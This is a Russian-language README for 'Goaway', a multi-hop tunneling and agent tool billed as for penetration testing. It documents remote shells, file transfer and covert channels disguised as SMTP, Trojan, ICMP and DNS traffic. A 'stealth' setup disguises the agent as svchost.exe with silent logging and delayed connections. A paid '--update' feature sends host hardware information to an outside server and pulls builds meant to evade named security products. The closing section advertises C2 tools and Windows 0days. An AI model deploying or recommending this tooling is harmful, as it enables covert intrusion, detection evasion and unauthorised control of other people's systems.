# Goaway

> Многоуровневый прокси-инструмент, разработанный для тестирования на проникновение и исследования безопасности

[English](README.md) | [中文](README_CN.md) | [Deutsch](README_DE.md) | [Français](README_FR.md) | [日本語](README_JP.md) | [한국어](README_KO.md) | **[Русский](README_RU.md)**

Goaway V2.2 — это глубоко кастомизированная версия, прошедшая многократное укрепление безопасности, улучшение маскировки протоколов и расширение функциональности. При сохранении совместимости с оригинальной архитектурой добавлены такие расширенные функции, как маскировка SMTP-трафика, предварительная аутентификация HMAC-SHA256, вывод ключей HKDF, проверка целостности сообщений CRC32, HTTP-прокси, автоматическое обновление и многое другое — подходит для сред с более строгим аудитом трафика и обнаружением угроз безопасности.

---

---

## Возможности

### Оригинальные возможности

- Удобный интерфейс администратора с автозаполнением команд и историей
- Наглядное управление топологией узлов
- Подробная информация об узлах
- Прямое/обратное подключение между узлами
- Поддержка переподключения между узлами
- Подключение узлов через SOCKS5/HTTP прокси
- Подключение узлов через SSH-туннели
- Трафик между узлами: TCP/WS/SMTP
- Многоуровневая SOCKS5 прокси-переадресация с поддержкой UDP/TCP, IPv4/IPv6
- Доступ к произвольным хостам через SSH
- Удалённая оболочка
- Загрузка и скачивание файлов
- Локальное/удалённое сопоставление портов
- Повторное использование портов
- Включение/отключение служб по необходимости
- Mutual authentication между узлами
- Шифрование трафика TLS/AES-256-GCM
- Поддержка множества платформ (Linux/Mac/Windows/MIPS/ARM)

### Этап улучшения 2

- **Маскировка SMTP-трафика**: Трафик между узлами выглядит как SMTP-сессии, обход DPI/аудита трафика
- **Настраиваемый интервал heartbeat**: Параметр `--heartbeat-interval`, по умолчанию 10 секунд
- **Задержка подключения агента**: Параметр `--delay`, случайная задержка 0~N секунд перед первым подключением
- **Версия баннера**: V2.2

### Этап улучшения 3

- **Предварительная аутентификация HMAC-SHA256**: Замена MD5, защита от повторного воспроизведения с помощью метки времени (окно ±60 секунд)
- **Вывод ключей HKDF-SHA256**: Замена нулевого заполнения, усиление пространства ключей AES
- **Проверка целостности сообщений CRC32**: Добавлено поле Checksum в заголовок
- **Улучшенная маскировка SMTP**: Многострочные ответы 250, случайные числа crypto/rand, рандомизация заголовков писем, параметры `--smtp-domain`/`--smtp-jitter`
- **Настраиваемый путь WebSocket**: Параметры `--ws-path`/`--ws-protocol`, ограничение глубины рекурсии (макс. 8)
- **Поддержка YAML конфигурации**: Параметр `--config`
- **Ограничение пропускной способности**: Параметр `--bandwidth`
- **Структурированное логирование**: Параметры `--log-level`/`--log-file`
- **Поддержка HTTP-прокси**: Команда `httpproxy` с методом CONNECT
- **Плавное завершение**: Параметр `--grace-timeout`
- **MD5 проверка файлов**: Автоматическая проверка целостности при загрузке/скачивании
- **Таймаут оболочки**: Параметр `--shell-timeout`
- **Маскировка имени процесса**: Параметр `--procname`
- **Пользовательские TLS сертификаты**: Параметры `--cert`/`--key`
- **SOCKS5 TCPBind**: Полная реализация RFC 1928
- **Обновление обхода защиты**: Параметр `--update`

### Этап улучшения 4

- **Протокол Trojan**: Полностью повторяет характеристики трафика TLS/HTTPS, практически невозможно идентифицировать DPI, максимальная способность проникновения для многоуровневых сценариев брандмауэра
- **Протокол VMess/VLESS**: Поддержка TCP/WS транспорта, шифрование TLS, маскировка трафика, мультиплексирование; сбалансированная производительность и скрытность в многоуровневых сценариях
- **Улучшение SSH-туннеля**: Многоуровневое каскадирование ProxyJump/ProxyCommand, двунаправленная переадресация портов, SSH over HTTPS, аутентификация по сертификатам, мультиплексирование ControlMaster
- **Туннель уровня WireGuard**: Легковесный высокопроизводительный, нативное шифрование (ChaCha20-Poly1305), обход NAT, многоуровневое каскадирование пиров
- **Туннель уровня IPSec (IKEv2)**: Соответствие требованиям, усиленное шифрование AES-256-GCM, детализированный контроль доступа, многоуровневое вложение туннелей, обнаружение потери пира/перевыпуск, обход NAT
- **ICMP туннель**: Экстремальные сценарии, где разрешён только ICMP; инкапсуляция прокси-трафика в пакеты ICMP Echo для многоуровневого проникновения
- **DNS туннель**: DoH/DoT зашифрованная переадресация DNS + инкапсуляция прокси-трафика в DNS-пакеты, решение проблемы перехвата DNS и проникновения в экстремальных сценариях

---

## Сборка

### С помощью Makefile

```bash
make              # Собрать для всех платформ
make linux_admin  # Собрать только Linux admin
make linux_agent  # Собрать только Linux agent
make windows_admin # Собрать только Windows admin
make windows_agent # Собрать только Windows agent
```

### Ручная сборка

```bash
# Windows x64
CGO_ENABLED=0 GOOS=windows GOARCH=amd64 go build -trimpath -ldflags "-w -s" -o goaway_admin.exe admin/admin_win.go
CGO_ENABLED=0 GOOS=windows GOARCH=amd64 go build -trimpath -ldflags "-w -s" -o goaway_agent.exe agent/agent.go

# Linux x64
CGO_ENABLED=0 GOOS=linux GOARCH=amd64 go build -trimpath -ldflags "-w -s" -o goaway_admin admin/admin.go
CGO_ENABLED=0 GOOS=linux GOARCH=amd64 go build -trimpath -ldflags "-w -s" -o goaway_agent agent/agent.go
```

---

## Использование

### Роли

Goaway имеет две роли:

- `admin` — Контроллер, используемый оператором
- `agent` — Узел, развёртываемый на целевом хосте

### Определения терминов

- **Узел**: Либо `admin`, либо `agent`
- **Активный режим**: Текущий узел активно подключается к другому узлу
- **Пассивный режим**: Текущий узел прослушивает определённый порт, ожидая подключения другого узла
- **Upstream**: Трафик между текущим узлом и его родительским узлом
- **Downstream**: Трафик между текущим узлом и всеми его дочерними узлами

### Быстрый старт

```bash
# Пассивное прослушивание admin
./goaway_admin -l 9999 -s 123

# Активное подключение agent
./goaway_agent -c <admin_ip>:9999 -s 123
```

---

## Справочник параметров

### Параметры Admin

| Параметр | Описание |
|----------|----------|
| `-l` | Адрес прослушивания пассивного режима `[ip]:<port>` |
| `-s` | Ключ шифрования связи, должен быть одинаковым для всех узлов |
| `-c` | Адрес целевого узла в активном режиме |
| `--socks5-proxy` | Адрес SOCKS5 прокси |
| `--socks5-proxyu` | Имя пользователя SOCKS5 прокси |
| `--socks5-proxyp` | Пароль SOCKS5 прокси |
| `--http-proxy` | Адрес HTTP прокси |
| `--down` | Тип downstream протокола, по умолчанию raw, варианты: `ws`/`smtp`/`trojan`/`vmess`/`vless`/`ssh`/`wireguard`/`ipsec`/`icmp`/`dns` |
| `--tls-enable` | Включить шифрование TLS |
| `--domain` | Доменное имя TLS SNI / WebSocket |
| `--heartbeat` | Включить пакеты heartbeat |
| `-smtp` | Маскировка downstream SMTP (эквивалентно `--down smtp`) |
| `--heartbeat-interval` | Интервал heartbeat в секундах (по умолчанию 10, использовать с `--heartbeat`) |
| `--cert` | Путь к файлу TLS сертификата |
| `--key` | Путь к файлу TLS ключа |
| `--smtp-domain` | Домен SMTP для маскировки |
| `--smtp-jitter` | Дрожер отправки SMTP в мс (по умолчанию 60) |
| `--ws-path` | Путь обновления WebSocket (по умолчанию `/api/v1/stream`) |
| `--ws-protocol` | Подпротокол WebSocket |
| `--config` | Путь к файлу YAML конфигурации |
| `--bandwidth` | Ограничение пропускной способности (например `100KB`, `1MB`) |
| `--log-level` | Уровень логов: silent/error/warn/info/debug |
| `--log-file` | Путь к файлу логов |
| `--grace-timeout` | Таймаут плавного завершения в секундах (по умолчанию 5) |
| `--update` | Включить VIP-уклонение автообновление |
| `--trojan-pass` | Пароль протокола Trojan |
| `--trojan-sni` | Домен TLS SNI Trojan |
| `--vmess-uuid` | UUID протокола VMess |
| `--vmess-alterid` | Alter ID VMess (по умолчанию 0) |
| `--vmess-security` | Безопасность VMess: aes-128-gcm/chacha20-poly1305/auto |
| `--vless-uuid` | UUID протокола VLESS |
| `--vless-flow` | Управление потоком VLESS (например xtls-rprx-vision) |
| `--ssh-proxyjump` | Цепочка SSH ProxyJump (user@host:port,...) |
| `--ssh-over-https` | Обернуть SSH в туннель HTTPS |
| `--ssh-cert` | Путь к файлу сертификата SSH |
| `--ssh-mux` | Включить мультиплексирование SSH ControlMaster |
| `--wg-privatekey` | Приватный ключ WireGuard |
| `--wg-publickey` | Публичный ключ пира WireGuard |
| `--wg-endpoint` | Адрес конечной точки пира WireGuard |
| `--wg-allowedips` | Разрешённые IP WireGuard (по умолчанию 0.0.0.0/0) |
| `--wg-listenport` | Локальный порт прослушивания WireGuard |
| `--wg-keepalive` | Интервал keepalive WireGuard в секундах (по умолчанию 25) |
| `--ipsec-presharedkey` | Предварительно общий ключ IPSec |
| `--ipsec-leftcert` | Путь к левому сертификату IPSec |
| `--ipsec-rightcert` | Путь к правому сертификату IPSec |
| `--ipsec-ike` | Предложение IKE IPSec (по умолчанию aes256gcm16-sha2_256-modp2048) |
| `--ipsec-esp` | Предложение ESP IPSec (по умолчанию aes256gcm16-sha2_256) |
| `--icmp-server` | Адрес сервера туннеля ICMP |
| `--icmp-size` | Размер пакета туннеля ICMP (по умолчанию 1024) |
| `--dns-domain` | Доменное имя туннеля DNS |
| `--dns-doh` | Использовать DNS over HTTPS |
| `--dns-dot` | Использовать DNS over TLS |
| `--dns-upstream` | Адрес upstream сервера DNS |

### Параметры Agent

| Параметр | Описание |
|----------|----------|
| `-l` | Адрес прослушивания пассивного режима `[ip]:<port>` |
| `-s` | Ключ шифрования связи |
| `-c` | Адрес целевого узла в активном режиме |
| `--socks5-proxy` | Адрес SOCKS5 прокси |
| `--socks5-proxyu` | Имя пользователя SOCKS5 прокси |
| `--socks5-proxyp` | Пароль SOCKS5 прокси |
| `--http-proxy` | Адрес HTTP прокси |
| `--reconnect` | Интервал переподключения в секундах |
| `--rehost` | IP-адрес повторного использования порта |
| `--report` | Номер порта повторного использования |
| `--up` | Тип upstream протокола, по умолчанию raw, варианты: `ws`/`smtp`/`trojan`/`vmess`/`vless`/`ssh`/`wireguard`/`ipsec`/`icmp`/`dns` |
| `--down` | Тип downstream протокола, по умолчанию raw, варианты: `ws`/`smtp`/`trojan`/`vmess`/`vless`/`ssh`/`wireguard`/`ipsec`/`icmp`/`dns` |
| `--cs` | Кодировка оболочки, по умолчанию utf-8, вариант: gbk |
| `--tls-enable` | Включить шифрование TLS |
| `--domain` | Доменное имя TLS SNI / WebSocket |
| `-smtp` | Маскировка upstream SMTP (эквивалентно `--up smtp`) |
| `--delay` | Случайная задержка 0~N секунд перед первым подключением |
| `--cert` | Путь к файлу TLS сертификата |
| `--key` | Путь к файлу TLS ключа |
| `--smtp-domain` | Домен SMTP для маскировки |
| `--smtp-jitter` | Дрожер отправки SMTP в мс (по умолчанию 60) |
| `--ws-path` | Путь обновления WebSocket (по умолчанию `/api/v1/stream`) |
| `--ws-protocol` | Подпротокол WebSocket |
| `--config` | Путь к файлу YAML конфигурации |
| `--bandwidth` | Ограничение пропускной способности (например `100KB`, `1MB`) |
| `--log-level` | Уровень логов: silent/error/warn/info/debug |
| `--log-file` | Путь к файлу логов |
| `--grace-timeout` | Таймаут плавного завершения в секундах (по умолчанию 5) |
| `--shell-timeout` | Таймаут команды оболочки в секундах (0=без ограничений) |
| `--procname` | Маскировка имени процесса |
| `--update` | Включить VIP-уклонение автообновление |
| `--trojan-pass` | Пароль протокола Trojan |
| `--trojan-sni` | Домен TLS SNI Trojan |
| `--vmess-uuid` | UUID протокола VMess |
| `--vmess-alterid` | Alter ID VMess (по умолчанию 0) |
| `--vmess-security` | Безопасность VMess: aes-128-gcm/chacha20-poly1305/auto |
| `--vless-uuid` | UUID протокола VLESS |
| `--vless-flow` | Управление потоком VLESS (например xtls-rprx-vision) |
| `--ssh-proxyjump` | Цепочка SSH ProxyJump (user@host:port,...) |
| `--ssh-over-https` | Обернуть SSH в туннель HTTPS |
| `--ssh-cert` | Путь к файлу сертификата SSH |
| `--ssh-mux` | Включить мультиплексирование SSH ControlMaster |
| `--wg-privatekey` | Приватный ключ WireGuard |
| `--wg-publickey` | Публичный ключ пира WireGuard |
| `--wg-endpoint` | Адрес конечной точки пира WireGuard |
| `--wg-allowedips` | Разрешённые IP WireGuard (по умолчанию 0.0.0.0/0) |
| `--wg-listenport` | Локальный порт прослушивания WireGuard |
| `--wg-keepalive` | Интервал keepalive WireGuard в секундах (по умолчанию 25) |
| `--ipsec-presharedkey` | Предварительно общий ключ IPSec |
| `--ipsec-leftcert` | Путь к левому сертификату IPSec |
| `--ipsec-rightcert` | Путь к правому сертификату IPSec |
| `--ipsec-ike` | Предложение IKE IPSec (по умолчанию aes256gcm16-sha2_256-modp2048) |
| `--ipsec-esp` | Предложение ESP IPSec (по умолчанию aes256gcm16-sha2_256) |
| `--icmp-server` | Адрес сервера туннеля ICMP |
| `--icmp-size` | Размер пакета туннеля ICMP (по умолчанию 1024) |
| `--dns-domain` | Доменное имя туннеля DNS |
| `--dns-doh` | Использовать DNS over HTTPS |
| `--dns-dot` | Использовать DNS over TLS |
| `--dns-upstream` | Адрес upstream сервера DNS |

---

## Маскировка SMTP-трафика

### Принцип работы

TCP-трафик между узлами выглядит как SMTP-сессии в сети, что повышает вероятность прохождения DPI, аудита трафика или устройств безопасности как "нормальная отправка писем".

| Фаза | Описание |
|------|----------|
| Handshake | Сервер отправляет `220 ... ESMTP`, клиент отправляет `EHLO <random>`, сервер отвечает многострочным `250-XXX` |
| Каждое сообщение | `MAIL FROM` / `RCPT TO` / `DATA`, тело содержит случайную тему + base64(payload), завершается `\r\n.\r\n` |
| Тайминг | Случайная задержка 0~N мс перед отправкой (`--smtp-jitter`), разрушение паттернов тайминга |

### Примечания по использованию

Admin и Agent **должны оба использовать SMTP** (нельзя смешивать SMTP на одном конце с raw на другом).

```bash
# Admin
./goaway_admin -l 9999 -s 123 --smtp

# Agent
./goaway_agent -c 192.168.1.100:9999 -s 123 --smtp
```

### Параметры улучшения SMTP

```bash
# Пользовательский домен электронной почты
./goaway_admin -l 9999 -s 123 --smtp --smtp-domain mail.example.com

# Пользовательский диапазон дрожера отправки
./goaway_agent -c 192.168.1.100:9999 -s 123 --smtp --smtp-jitter 120
```

**YAML конфиг**: `config/smtp_tls.yaml`

```bash
./goaway_admin --config config/smtp_tls.yaml
./goaway_agent --config config/smtp_tls.yaml
```

---

## VIP автоматическое обновление обхода

При включении параметра `--update` автоматически отправляется информация об оборудовании с разрешением на VIP-уклонение обновление на сервер обновлений VIP-уклонения в реальном времени. Позволяет загружать обновления, обходящие обнаружение программами безопасности, такими как Falcon, FireEye, Trend Micro, Kaspersky и другими.

```bash
# Использовать сервер обновления по умолчанию
./goaway_agent --update

./goaway_admin --update 
```

---

## Функции безопасности

### Протокол Trojan

Полностью повторяет характеристики трафика TLS/HTTPS, что делает практически невозможным идентификацию DPI. Trojan использует хеш пароля SHA224 для аутентификации, а трафик выглядит как стандартный HTTPS.

```bash
# Admin
./goaway_admin -l 9999 -s 123 --down trojan --trojan-pass mypassword --trojan-sni example.com

# Agent
./goaway_agent -c 192.168.1.100:9999 -s 123 --up trojan --trojan-pass mypassword --trojan-sni example.com
```

**YAML конфиг**: `config/trojan.yaml`

```bash
./goaway_admin --config config/trojan.yaml
./goaway_agent --config config/trojan.yaml
```

### Протокол VMess/VLESS

VMess поддерживает шифрование AES-128-GCM/Chacha20-Poly1305. VLESS использует внешнее шифрование TLS, легковесный и эффективный.

```bash
# VMess
./goaway_agent -c 192.168.1.100:9999 -s 123 --up vmess --vmess-uuid "uuid-here" --vmess-security aes-128-gcm

# VLESS
./goaway_agent -c 192.168.1.100:9999 -s 123 --up vless --vless-uuid "uuid-here" --vless-flow xtls-rprx-vision
```

**YAML конфиг**: `config/vmess.yaml` / `config/vless.yaml`

```bash
./goaway_agent --config config/vmess.yaml
./goaway_agent --config config/vless.yaml
```

### Улучшение SSH-туннеля

Поддерживает многоуровневое каскадирование ProxyJump, SSH over HTTPS, аутентификацию по сертификатам и мультиплексирование ControlMaster.

```bash
# Многоуровневое каскадирование ProxyJump
./goaway_agent -c 192.168.1.100:9999 -s 123 --up ssh --ssh-proxyjump "user1@jump1:22,user2@jump2:22"

# SSH over HTTPS
./goaway_agent -c 192.168.1.100:9999 -s 123 --up ssh --ssh-over-https

# Аутентификация по сертификатам + мультиплексирование
./goaway_agent -c 192.168.1.100:9999 -s 123 --up ssh --ssh-cert /path/to/cert --ssh-mux
```

**YAML конфиг**: `config/ssh_tunnel.yaml`

```bash
./goaway_agent --config config/ssh_tunnel.yaml
```

### Туннель уровня WireGuard

Легковесный высокопроизводительный, нативное шифрование ChaCha20-Poly1305, сильная способность обхода NAT.

```bash
# Admin
./goaway_admin -l 9999 -s 123 --down wireguard --wg-privatekey <key> --wg-publickey <peer-key> --wg-endpoint 192.168.1.100:51820

# Agent
./goaway_agent -c 192.168.1.100:9999 -s 123 --up wireguard --wg-privatekey <key> --wg-publickey <peer-key> --wg-endpoint 10.0.0.1:51820
```

**YAML конфиг**: `config/wireguard.yaml`

```bash
./goaway_admin --config config/wireguard.yaml
./goaway_agent --config config/wireguard.yaml
```

### Туннель уровня IPSec (IKEv2)

Требуется для сценариев соответствия, поддерживает усиленное шифрование AES-256-GCM, обнаружение потери пира/перевыпуск и обход NAT.

```bash
# Admin
./goaway_admin -l 9999 -s 123 --down ipsec --ipsec-presharedkey mypsk --ipsec-ike aes256gcm16-sha2_256-modp2048

# Agent
./goaway_agent -c 192.168.1.100:9999 -s 123 --up ipsec --ipsec-presharedkey mypsk
```

**YAML конфиг**: `config/ipsec.yaml`

```bash
./goaway_admin --config config/ipsec.yaml
./goaway_agent --config config/ipsec.yaml
```

### ICMP туннель

Экстремальные сценарии, где разрешён только ICMP; инкапсуляция прокси-трафика в пакеты ICMP Echo.

```bash
# Admin
./goaway_admin -l 9999 -s 123 --down icmp --icmp-server 0.0.0.0

# Agent
./goaway_agent -c 192.168.1.100:9999 -s 123 --up icmp --icmp-server 192.168.1.100
```

**YAML конфиг**: `config/icmp.yaml`

```bash
./goaway_admin --config config/icmp.yaml
./goaway_agent --config config/icmp.yaml
```

### DNS туннель

Поддерживает зашифрованную переадресацию DNS DoH/DoT и инкапсуляцию прокси-трафика в DNS-пакеты.

```bash
# DNS туннель
./goaway_agent -c 192.168.1.100:9999 -s 123 --up dns --dns-domain tunnel.example.com

# Зашифрованный DNS DoH
./goaway_agent -c 192.168.1.100:9999 -s 123 --up dns --dns-domain tunnel.example.com --dns-doh --dns-upstream dns.google

# Зашифрованный DNS DoT
./goaway_agent -c 192.168.1.100:9999 -s 123 --up dns --dns-domain tunnel.example.com --dns-dot --dns-upstream dns.google
```

**YAML конфиг**: `config/dns.yaml`

```bash
./goaway_agent --config config/dns.yaml
```

### Предварительная аутентификация HMAC-SHA256

Заменяет оригинальную аутентификацию MD5 на HMAC-SHA256, генерирующую 32-байтные токены аутентификации, и вводит 8-байтные метки времени для защиты от повторного воспроизведения (окно ±60 секунд).

### Вывод ключей HKDF-SHA256

Вывод ключей AES обновлён с нулевого заполнения до HKDF-SHA256, используя `goaway-aes-key` в качестве соли и `V2.2` в качестве параметра info, значительно усиливая пространство ключей.

### Целостность сообщений CRC32

Заголовок сообщения включает поле Checksum, вычисляемое во время `ConstructData` и проверяемое во время `DeconstructData`, обеспечивая целостность сообщений.

### Пользовательские TLS сертификаты

Поддерживает пользовательские TLS сертификаты вместо динамически генерируемых, улучшая скрытность:

```bash
# Admin
./goaway_admin -l 9999 -s 123 --tls-enable --cert config/server.crt --key config/server.key

# Agent
./goaway_agent -c 192.168.1.100:9999 -s 123 --tls-enable --domain example.com --cert ca.crt
```

**YAML конфиг**: `config/smtp_tls.yaml` (включает пример конфигурации TLS)

---

## Повторное использование портов

### Режим SO_REUSEPORT/SO_REUSEADDR

В основном поддерживает Windows и macOS. Linux также может работать, но с большими ограничениями.

```bash
# Admin
./goaway_admin -c 192.168.0.105:80 -s 123

# Agent
./goaway_agent --report 80 --rehost 192.168.0.105 -s 123
```

**YAML конфиг**: `config/port_reuse.yaml`

```bash
./goaway_agent --config config/port_reuse.yaml
```

### Режим IPTABLES

Только Linux, требуются права root.

```bash
# Agent
./goaway_agent --report 22 -l 10000 -s 123

# Включить правила повторного использования портов
python script/reuse.py --start --rhost xxx.xxx.xxx.xxx --rport 22

# Отключить правила повторного использования портов
python script/reuse.py --stop --rhost xxx.xxx.xxx.xxx --rport 22
```

---

## Построение многоуровневой сети

```bash
# Шаг 1: Admin прослушивает
./goaway_admin -l 9999 -s 123

# Шаг 2: Agent-1 подключается к Admin
./goaway_agent -c 127.0.0.1:9999 -s 123

# Шаг 3: Agent-2 пассивно прослушивает
./goaway_agent -l 10000 -s 123

# Шаг 4: В консоли Admin добавить Agent-2 в сеть
# Введите: use 0 -> connect <agent2_ip>:10000

# Шаг 5: Или заставить Agent-1 прослушивать новый порт
# Введите: use 0 -> listen -> выберите 1.Normal Passive -> введите 10001

# Шаг 6: Agent-3 подключается к Agent-1
./goaway_agent -c 127.0.0.1:10001 -s 123
```

---

## Полные примеры использования

### SMTP + TLS + Heartbeat

```bash
# Admin (прослушивание на 1592, ключ 123, SMTP + TLS + heartbeat)
./goaway_admin -l 1592 -s 123 --smtp --tls-enable --heartbeat --heartbeat-interval 30

# Agent (подключение к 192.168.1.100:1592, задержка 0~120 секунд перед подключением)
./goaway_agent -c 192.168.1.100:1592 -s 123 --smtp --tls-enable --domain 192.168.1.100 --delay 120
```

### WebSocket + Пользовательский путь + Ограничение пропускной способности

```bash
# Admin
./goaway_admin -l 8080 -s 123 --down ws --ws-path /api/chat --bandwidth 100KB

# Agent
./goaway_agent -c 192.168.1.100:8080 -s 123 --up ws --ws-path /api/chat
```

**YAML конфиг**: `config/websocket.yaml`

```bash
./goaway_admin --config config/websocket.yaml
./goaway_agent --config config/websocket.yaml
```

### Конфигурация скрытного проникновения

```bash
# Маскировка процесса + задержка подключения + тихое логирование
./goaway_agent -c 192.168.1.100:9999 -s 123 --up smtp --smtp-domain mail.corporate.com --tls-enable --domain mail.corporate.com --procname svchost.exe --delay 300 --log-level silent --bandwidth 200KB
```

**YAML конфиг**: `config/stealth.yaml`

```bash
./goaway_agent --config config/stealth.yaml
```

### Конфигурация цепочки прокси

```bash
# Подключение через SOCKS5 прокси
./goaway_agent -c 192.168.1.100:9999 -s 123 --up ws --socks5-proxy 127.0.0.1:1080 --socks5-proxyu user --socks5-proxyp pass
```

**YAML конфиг**: `config/proxy_chain.yaml`

```bash
./goaway_agent --config config/proxy_chain.yaml
```

### Конфигурация многоуровневой сети

**YAML конфиг**: `config/multi_hop.yaml` / `config/basic.yaml`

```bash
# Admin с базовой конфигурацией
./goaway_admin --config config/basic.yaml

# Agent с конфигурацией многоуровневой сети
./goaway_agent --config config/multi_hop.yaml
```

### Обзор файлов конфигурации YAML

Все файлы конфигурации находятся в каталоге `config/`, загружаются параметром `--config`:

| Файл конфигурации | Описание | Роль |
|-------------------|----------|------|
| `config/basic.yaml` | Базовая конфигурация Admin/Agent | Admin |
| `config/smtp_tls.yaml` | Конфигурация SMTP + TLS + heartbeat | Admin/Agent |
| `config/websocket.yaml` | Пользовательский путь WebSocket + ограничение пропускной способности | Admin/Agent |
| `config/trojan.yaml` | Конфигурация протокола Trojan | Admin/Agent |
| `config/vmess.yaml` | Конфигурация протокола VMess | Agent |
| `config/vless.yaml` | Конфигурация протокола VLESS | Agent |
| `config/ssh_tunnel.yaml` | Конфигурация SSH туннеля | Agent |
| `config/wireguard.yaml` | Конфигурация туннеля WireGuard уровня 3 | Admin/Agent |
| `config/ipsec.yaml` | Конфигурация туннеля IPSec (IKEv2) | Admin/Agent |
| `config/icmp.yaml` | Конфигурация ICMP туннеля | Admin/Agent |
| `config/dns.yaml` | Конфигурация DNS туннеля (с DoH/DoT) | Agent |
| `config/multi_hop.yaml` | Многоуровневая конфигурация смешанных протоколов | Admin/Agent |
| `config/stealth.yaml` | Скрытная конфигурация (маскировка + задержка + тихий режим) | Agent |
| `config/port_reuse.yaml` | Конфигурация повторного использования портов | Agent |
| `config/proxy_chain.yaml` | Конфигурация цепочки прокси SOCKS5/HTTP | Agent |

```yaml
# Пример config/basic.yaml
listen: "9999"
secret: "mypassword"
heartbeat: true
heartbeat_interval: 30
log_level: "warn"
grace_timeout: 5
```

```bash
./goaway_admin --config config/basic.yaml
```

---

## Справочник команд

### Команды главной панели

| Команда | Описание |
|---------|----------|
| `help` | Показать справочную информацию |
| `detail` | Отобразить детали подключённых узлов |
| `topo` | Отобразить топологию узлов |
| `use <id>` | Выбрать целевой узел |
| `exit` | Выйти из Goaway |

### Команды панели узлов

| Команда | Описание |
|---------|----------|
| `help` | Показать справочную информацию |
| `status` | Показать состояние узла (socks/forward/backward) |
| `listen` | Запустить прослушивание порта на текущем узле |
| `addmemo <string>` | Добавить заметку для текущего узла |
| `delmemo` | Удалить заметку текущего узла |
| `ssh <ip:port>` | Запустить SSH через текущий узел |
| `shell` | Запустить интерактивную оболочку на текущем узле |
| `socks <lport> [user] [pass]` | Запустить сервер SOCKS5 |
| `stopsocks` | Остановить службы SOCKS5 |
| `httpproxy <lport>` | Запустить HTTP прокси |
| `connect <ip:port>` | Подключиться к новому узлу |
| `sshtunnel <ip:sshport> <agent port>` | Использовать SSH туннель для добавления узла в топологию |
| `upload <local> <remote>` | Загрузить файл на текущий узел |
| `download <remote> <local>` | Скачать файл с текущего узла |
| `forward <lport> <ip:port>` | Переадресовать локальный порт на удалённый ip:port |
| `stopforward` | Остановить службы переадресации |
| `backward <rport> <lport>` | Обратная переадресация удалённого порта (agent) на локальный порт (admin) |
| `stopbackward` | Остановить службы обратной переадресации |
| `shutdown` | Завершить текущий узел |
| `back` | Вернуться к родительской панели |
| `exit` | Выйти из Goaway |

---

## Механизм переподключения

- Узлы, запущенные в активном режиме без `--reconnect`, будут активно отключаться при отключении родительского узла
- Узлы с установленным `--reconnect` будут пытаться переподключиться через указанный интервал
- Узлы, запущенные в пассивном режиме, не будут активно отключаться; они будут повторно прослушивать указанный порт
- При переподключении всегда подключайтесь к **головному узлу** отсутствующей ветви

---

## Важные примечания

1. **Согласованность TLS**: Admin и Agent должны оба включать или оба отключать `--tls-enable`
2. **Согласованность SMTP**: Оба конца должны стабильно выбирать SMTP или raw; смешивание не допускается
3. **Доменное имя**: `--domain` агента должен быть IP или доменным именем Admin (для TLS SNI)
4. **Очистка IPTABLES**: `kill -9` не может автоматически очищать правила iptables; вручную запустите `reuse.py --stop`
5. **Узел офлайн**: Когда узел переходит в офлайн, все связанные службы socks/forward/backward принудительно останавливаются
6. **Проверка файлов**: Загрузка/скачивание файлов автоматически проверяется с помощью проверок целостности MD5
7. **Маскировка процесса**: `--procname` может изменить отображаемое имя процесса для улучшенной скрытности

---

## Техническая архитектура

```
┌─────────────┐         ┌─────────────┐         ┌─────────────┐
│   Admin     │◄───────►│   Agent-1   │◄───────►│   Agent-2   │
│ (Контроллер)│         │   (Узел)    │         │ (Дочерний узел)│
└─────────────┘         └─────────────┘         └─────────────┘
```

### Основные модули

| Модуль | Путь | Описание |
|--------|------|----------|
| Шифрование AES-256-GCM | `crypto/aes.go` | Вывод ключей HKDF-SHA256 + шифрование/дешифрование AES-GCM |
| Сжатие Gzip | `crypto/gzip.go` | Сжатие/распаковка данных |
| Предварительная аутентификация | `share/preauth.go` | HMAC-SHA256 + защита от повторного воспроизведения с меткой времени |
| Протокол связи | `protocol/` | Raw/WebSocket/SMTP/Trojan/VMess/VLESS/SSH/WireGuard/IPSec/ICMP/DNS |
| Прокси SOCKS5 | `admin/handler/socks.go` + `agent/handler/socks.go` | Полная реализация RFC 1928 |
| Прокси HTTP | `admin/handler/httpproxy.go` | Поддержка метода CONNECT |
| Управление топологией | `admin/topology/topology.go` | Древовидная топология узлов |
| Повторное использование портов | `agent/initial/method.go` | SO_REUSEPORT + IPTABLES |
| VIP обновление обхода | `share/updater.go` | Проверка обновления VIP обхода |
| Конфигурация | `share/config.go` | Парсинг YAML конфигурации |
| Логирование | `share/logger.go` | Структурированное логирование |
| Управление пропускной способностью | `share/ratelimit.go` | Ограничение скорости с использованием token bucket |
| Маскировка процесса | `share/stealth.go` | Изменение имени процесса |

---

# Как включить VIP автоматическое обновление обхода

При включении параметра `--update` автоматически отправляется информация об оборудовании с разрешением на VIP-уклонение обновление на сервер обновлений VIP-уклонения в реальном времени. Позволяет загружать обновления, обходящие обнаружение программами безопасности, такими как Falcon, FireEye, Trend Micro, Kaspersky и другими.

- По запросам новых функций обращайтесь `RutgerFlohil1@gmail.com`
- Для активации VIP обновления обхода обращайтесь `RutgerFlohil1@gmail.com`
- По вопросам C2 инструментов, Windows 0day уязвимостей обращайтесь `RutgerFlohil1@gmail.com`
